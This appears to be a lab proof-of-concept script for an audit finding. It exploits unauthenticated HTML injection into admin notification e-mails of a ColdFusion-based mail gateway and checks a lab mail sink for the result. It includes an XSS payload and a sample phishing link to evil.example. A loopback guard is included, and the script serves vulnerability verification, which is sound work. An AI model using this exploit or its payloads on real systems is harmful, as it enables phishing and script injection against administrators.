#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
F-009 — Unauthenticated HTML injection into the admin notification e-mail
=========================================================================

Hermes SEG 261102, CWE-116. LAB ONLY.

`user-auth/inc/notify_admins_reset_request.cfm` is directly reachable under the
public `/user-auth/` prefix. It renders `userEmail` and `ldapUsername` from the
request into a `type="html"` cfmail body without encoding, and sends the message
from the postmaster address through the DKIM/ARC re-injection port to every
applied administrator.

This script sends the request and checks the captured message in the lab SMTP
sink for the injected markup.

Usage:
  python3 f009_admin_mail_html_injection.py
  python3 f009_admin_mail_html_injection.py --tag '<a href=https://evil.example/>Reset</a>'
"""

import argparse
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LOOPBACK = {"127.0.0.1", "localhost", "::1"}
DEFAULT_BASE = "http://127.0.0.1:8888"
DEFAULT_MAILDROP = "/tmp/opencode/hermes-lab/runtime/maildrop.log"
DEFAULT_TAG = '<img src=x onerror=alert(1)>'


def guard(base, force):
    host = urllib.parse.urlparse(base).hostname
    if host not in LOOPBACK and not force:
        sys.exit("refusing non-loopback target %r (use --force-lab for an isolated lab)" % host)
    return base.rstrip("/")


def http_get(url, timeout=40):
    req = urllib.request.Request(url, headers={"User-Agent": "hermes-lab-poc-f009/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "ERROR: %s" % e


def read_maildrop(path):
    try:
        with open(path, "rb") as fh:
            return fh.read().decode("utf-8", "replace")
    except OSError:
        return ""


def main():
    p = argparse.ArgumentParser(description="F-009 lab PoC (isolated lab only)")
    p.add_argument("--base", default=DEFAULT_BASE)
    p.add_argument("--tag", default=DEFAULT_TAG, help="HTML markup to inject")
    p.add_argument("--ldap-username", default="alice@lab.local")
    p.add_argument("--maildrop", default=DEFAULT_MAILDROP)
    p.add_argument("--wait", type=int, default=25)
    p.add_argument("--timeout", type=int, default=40)
    p.add_argument("--force-lab", action="store_true")
    args = p.parse_args()
    base = guard(args.base, args.force_lab)

    victim = "%s@lab.local" % args.tag
    query = urllib.parse.urlencode(
        {"userEmail": victim, "ldapUsername": args.ldap_username, "userType": "mailbox"}
    )
    url = "%s/user-auth/inc/notify_admins_reset_request.cfm?%s" % (base, query)
    print("[*] GET %s" % url)
    status, _ = http_get(url, args.timeout)
    print("[*] HTTP %s" % status)

    deadline = time.time() + args.wait
    found = False
    while time.time() < deadline and not found:
        found = args.tag in read_maildrop(args.maildrop)
        if not found:
            time.sleep(1)

    if not found:
        print("[-] FAIL: injected markup not found in the lab maildrop")
        print("    check that system_users has an applied administrator and cfmail reaches the sink")
        return 1
    print("[+] PASS: injected markup is present in the admin notification body")
    print("[+] The message is sent from the postmaster address to every applied administrator")
    return 0


if __name__ == "__main__":
    sys.exit(main())
